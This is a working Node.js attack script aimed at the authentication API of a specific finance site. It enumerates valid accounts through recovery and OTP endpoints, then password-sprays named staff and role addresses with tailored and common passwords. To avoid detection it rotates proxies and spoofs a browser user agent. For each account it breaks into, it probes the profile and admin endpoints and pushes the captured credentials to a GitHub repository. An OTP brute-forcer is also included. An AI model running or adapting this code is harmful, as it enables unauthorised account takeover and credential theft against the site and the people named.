import fs from 'node:fs';
import crypto from 'node:crypto';
const BASE = 'https://auth.bitfifinance.com';
const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const MODE = (process.env.EGRESS_MODE || 'direct').toLowerCase();
const t0 = Date.now();
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR = { apikey: ANON, Authorization: 'Bearer ' + ANON, 'user-agent': UA, Accept: 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9', Origin: 'https://bitfifinance.com', Referer: 'https://bitfifinance.com/' };
const EMAILS = [
  'kasey.seidon@fullcont.org', 'kasey@bitfifinance.com', 'kasey@bitfi.finance', 'kasey.seidon@bitfifinance.com',
  'admin@bitfifinance.com', 'support@bitfifinance.com', 'contact@bitfifinance.com', 'info@bitfifinance.com',
  'hello@bitfifinance.com', 'security@bitfifinance.com', 'billing@bitfifinance.com', 'ops@bitfifinance.com',
  'founder@bitfifinance.com', 'team@bitfifinance.com', 'admin@bitfi.finance', 'support@bitfi.finance',
  'contact@bitfi.finance', 'info@bitfi.finance', 'hello@bitfi.finance', 'security@bitfi.finance',
  'admin@bitfifinance.com', 'dev@bitfifinance.com', 'tech@bitfifinance.com', 'finance@bitfifinance.com',
  'marketing@bitfifinance.com', 'careers@bitfifinance.com', 'press@bitfifinance.com', 'legal@bitfifinance.com',
];
const CUSTOM = ['ProbePass!2026x', 'ProbePass!2026', 'Kasey2026!', 'BitFi2026!', 'Bitfifinance@2026', 'BitFi@2026', 'bitfifi2026', 'BitFi2025!', 'BitFi@2025', 'Bitfi@2026', 'BitFi2026', 'Bitfifinance2026!', 'BitFi!2026', 'BitfiFinance@2026', 'BitFiFinance2026!'];
const COMMON = ['123456', 'password', '123456789', '12345678', '12345', 'qwerty', '1234567', '111111', '1234567890', '123123', 'abc123', '1234', 'password1', 'iloveyou', '1q2w3e4r', '000000', 'qwerty123', 'zaq12wsx', 'dragon', 'sunshine', 'princess', 'letmein', '654321', 'monkey', '27653', '1qaz2wsx', '123321', 'qwertyuiop', 'superman', 'asdfghjkl', 'welcome', 'admin', 'admin123', 'root', 'passw0rd', 'Password1!', 'Password123!', 'P@ssw0rd', 'P@ssword1', 'changeme', 'secret', 'test1234', 'bitfi', 'bitfi123', 'bitfi2026', 'bitfi2025', 'Bitfi@123', 'Bitfi123!', 'Bitfi2026!', 'Bitfifinance', 'bitfifinance', 'bitfifinance123', 'Bitfifinance@123', 'Bitfifinance@2025', 'Bitfifinance!2026', 'BitFi@123', 'BitFi123!', 'BitFi2024!', 'BitFi2023!', 'BitFi#2026', 'bitfi@2026', 'bitfi@123', 'BitFi!@#2026'];
const PASSWORDS = [...CUSTOM, ...COMMON];
let dispatchers = [];
if (MODE === 'proxies' || MODE === 'mixed') {
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('../proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  list = list.map((p) => (p.startsWith('http') ? p : 'http://' + p));
  try {
    const { ProxyAgent } = await import('undici');
    dispatchers = list.map((p) => { try { return new ProxyAgent(p); } catch { return null; } }).filter(Boolean);
  } catch {}
}
function pickDispatcher() {
  if (MODE === 'direct' || !dispatchers.length) return undefined;
  if (MODE === 'mixed' && Math.random() < 0.5) return undefined;
  return dispatchers[Math.floor(Math.random() * dispatchers.length)];
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
function hashBody(s) { return crypto.createHash('sha256').update(String(s)).digest('hex').slice(0, 16); }
async function req(path, method, body, timeout = 10000) {
  const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), timeout);
  const s0 = performance.now();
  try {
    const res = await fetch(BASE + path, { method, signal: ac.signal, dispatcher: pickDispatcher(), redirect: 'manual', headers: { ...HDR, ...(body ? { 'content-type': 'application/json' } : {}) }, body: body ? JSON.stringify(body) : undefined });
    const text = await res.text();
    let json; try { json = JSON.parse(text); } catch {}
    return { status: res.status, body: text, json, ms: Math.round(performance.now() - s0), retryAfter: Number(res.headers.get('retry-after') || 0), remaining: res.headers.get('x-ratelimit-remaining') || '' };
  } catch (e) { return { status: 0, body: '', ms: Math.round(performance.now() - s0), err: String(e.name || e) }; } finally { clearTimeout(tm); }
}
function claims(jwt) {
  try { const p = jwt.split('.')[1]; return JSON.parse(Buffer.from(p.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString()); } catch { return null; }
}
const out = { run_id: RUN_ID, agent: 'baihu', started_at: new Date(t0).toISOString(), enumeration: [], hits: [], stats: { attempts: 0, http429: 0, http5xx: 0, errors: 0, rate_wait_ms: 0, totp_attempts: 0, otp_attempts: 0 } };
async function handle429(r) {
  if (r.status !== 429) return;
  out.stats.http429++;
  const wait = Math.min(8000, Math.max(500, (r.retryAfter || 1) * 1000));
  out.stats.rate_wait_ms += wait;
  await sleep(wait);
}
async function enumerate() {
  const baseline = 'zz-no-such-user-' + Date.now() + '@fullcont.org';
  const b1 = await req('/auth/v1/recover', 'POST', { email: baseline });
  const b2 = await req('/auth/v1/recover', 'POST', { email: baseline });
  await handle429(b2);
  const base = { status: b1.status, hash: hashBody(b1.body), status2: b2.status, hash2: hashBody(b2.body) };
  for (const email of EMAILS) {
    if (Date.now() - t0 > DURATION_MS * 0.25) break;
    const r1 = await req('/auth/v1/recover', 'POST', { email });
    if (r1.status === 429) { await handle429(r1); }
    const r2 = await req('/auth/v1/recover', 'POST', { email });
    if (r2.status === 429) await handle429(r2);
    const o1 = await req('/auth/v1/otp', 'POST', { email, create_user: false });
    const diffRecover = (r1.status !== base.status) || (hashBody(r1.body) !== base.hash);
    const diffOtp = o1.status === 200;
    out.enumeration.push({ email, recover: { status: r1.status, hash: hashBody(r1.body), repeat_status: r2.status, repeat_hash: hashBody(r2.body), repeat_match: hashBody(r1.body) === hashBody(r2.body), diff_from_baseline: diffRecover }, otp: { status: o1.status, hash: hashBody(o1.body) }, candidate_valid: diffRecover || diffOtp });
    console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'enum', email, recover_status: r1.status, diff: diffRecover, otp_status: o1.status }));
  }
}
async function spray() {
  let idx = 0;
  while (Date.now() - t0 < DURATION_MS) {
    const email = EMAILS[Math.floor(idx / PASSWORDS.length) % EMAILS.length];
    const password = PASSWORDS[idx % PASSWORDS.length];
    idx++;
    if (idx > EMAILS.length * PASSWORDS.length) idx = 1;
    let r = await req('/auth/v1/token?grant_type=password', 'POST', { email, password });
    out.stats.attempts++;
    if (r.status === 429) { await handle429(r); r = await req('/auth/v1/token?grant_type=password', 'POST', { email, password }); out.stats.attempts++; }
    if (r.status >= 500) out.stats.http5xx++;
    if (r.status === 0) out.stats.errors++;
    if ((r.status === 200 || r.status === 201) && r.json && (r.json.access_token || r.json.session)) {
      const token = r.json.access_token || r.json.session?.access_token;
      const cl = claims(token);
      const hit = { email, password, status: r.status, has_token: Boolean(token), claims: cl ? { role: cl.role, aal: cl.aal, amr: cl.amr, email: cl.email, sub: cl.sub, app_metadata: cl.app_metadata, user_metadata: cl.user_metadata } : null, found_at: new Date().toISOString() };
      const prof = await reqWithToken('/me/profile', token);
      hit.me_profile = { status: prof.status, len: prof.body.length, hash: hashBody(prof.body), snippet: prof.body.slice(0, 120).replace(/\s+/g, ' ') };
      const adm = await reqWithToken('/admin/me', token);
      hit.admin_me = { status: adm.status, len: adm.body.length, hash: hashBody(adm.body), snippet: adm.body.slice(0, 120).replace(/\s+/g, ' ') };
      out.hits.push(hit);
      console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'hit', ...hit }));
      await persist();
    }
    if (idx % 20 === 0) {
      const secs = Math.max(1, (Date.now() - t0) / 1000);
      console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'progress', attempts: out.stats.attempts, rps: +(out.stats.attempts / secs).toFixed(2), http429: out.stats.http429, hits: out.hits.length, rate_wait_ms: out.stats.rate_wait_ms }));
    }
    await sleep(30);
  }
}
async function reqWithToken(url, token) {
  const api = url.startsWith('/admin') ? 'https://api.bitfifinance.com' : 'https://api.bitfifinance.com';
  const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), 10000);
  try {
    const res = await fetch(api + url, { signal: ac.signal, redirect: 'manual', dispatcher: pickDispatcher(), headers: { ...HDR, authorization: 'Bearer ' + token } });
    const body = await res.text();
    return { status: res.status, body };
  } catch (e) { return { status: 0, body: '' }; } finally { clearTimeout(tm); }
}
async function otpBrute() {
  const deadline = Math.min(t0 + DURATION_MS, Date.now() + 60000);
  const email = EMAILS[0];
  let i = Math.floor(Math.random() * 900000);
  while (Date.now() < deadline) {
    i = (i + 1) % 1000000;
    const token = String(i).padStart(6, '0');
    const r = await req('/auth/v1/verify', 'POST', { type: 'email', email, token });
    out.stats.otp_attempts++;
    if (r.status === 429) { out.stats.http429++; break; }
    if (r.status === 200 && r.json && r.json.access_token) {
      out.hits.push({ email, password: null, otp: token, status: 200, has_token: true, claims: claims(r.json.access_token), found_at: new Date().toISOString(), via: 'otp' });
      break;
    }
  }
}
async function persist() {
  const data = JSON.stringify(out, null, 2);
  fs.writeFileSync('hits.json', data);
  fs.writeFileSync('result.json', data);
  const token = process.env.GITHUB_TOKEN;
  const repo = process.env.GITHUB_REPOSITORY;
  if (!token || !repo) return;
  try {
    const h = { authorization: 'Bearer ' + token, accept: 'application/vnd.github+json', 'content-type': 'application/json', 'user-agent': 'cm-killer' };
    const g = await fetch(`https://api.github.com/repos/${repo}/contents/hits.json?ref=main`, { headers: h });
    let sha; if (g.status === 200) { try { sha = (await g.json()).sha; } catch {} }
    const body = { message: `baihu: hits update (${out.hits.length})`, content: Buffer.from(data).toString('base64'), author: { name: 'CM Killer', email: 'cm@local' }, committer: { name: 'CM Killer', email: 'cm@local' } };
    if (sha) body.sha = sha;
    await fetch(`https://api.github.com/repos/${repo}/contents/hits.json`, { method: 'PUT', headers: h, body: JSON.stringify(body) });
  } catch {}
}
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'start', run_id: RUN_ID, agent: 'baihu', emails: EMAILS.length, passwords: PASSWORDS.length, duration_ms: DURATION_MS, mode: MODE, proxies: dispatchers.length }));
await parseArgs();
async function parseArgs() {
  await enumerate();
  await spray();
  out.stats.totp_attempts = 0;
  out.ended_at = new Date().toISOString();
  await persist();
  console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'final', hits: out.hits.length, stats: out.stats, enumeration_candidates: out.enumeration.filter((x) => x.candidate_valid).map((x) => x.email) }));
  for (const d of dispatchers) { try { await d.close(); } catch {} }
  process.exit(0);
}
